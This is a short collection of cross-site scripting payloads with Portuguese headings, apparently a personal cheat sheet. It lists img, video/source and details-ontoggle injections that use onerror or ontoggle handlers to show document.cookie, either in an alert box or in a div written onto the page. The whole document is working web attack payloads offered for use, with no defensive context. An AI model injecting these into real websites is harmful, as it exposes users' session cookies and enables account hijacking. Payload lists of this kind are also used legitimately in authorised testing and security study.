

Payload 1: explorando carregar item inexistente 

Na janela de alerta:
<img src="x" onerror="alert(document.cookie)">

Impresso na página:
<img src="x" onerror="
  var div = document.getElementById('cookieDisplay');
  if(!div) {
    div = document.createElement('div');
    div.id = 'cookieDisplay';
    document.body.appendChild(div);
  }
  div.innerText = 'Cookie value: ' + document.cookie;
  this.onerror = null;
">

<video><source onerror="
  var div = document.getElementById('cookieDisplay');
  if(!div) {
    div = document.createElement('div');
    div.id = 'cookieDisplay';
    document.body.appendChild(div);
  }
  div.innerText = 'Cookie value: ' + document.cookie;
  this.onerror = null;
">

On toggle:
<details open ontoggle=alert(document.cookie) onerror="
  var div = document.getElementById('cookieDisplay');
  if(!div) {
    div = document.createElement('div');
    div.id = 'cookieDisplay';
    document.body.appendChild(div);
  }
  div.innerText = 'Cookie value: ' + document.cookie;
  this.onerror = null;
">




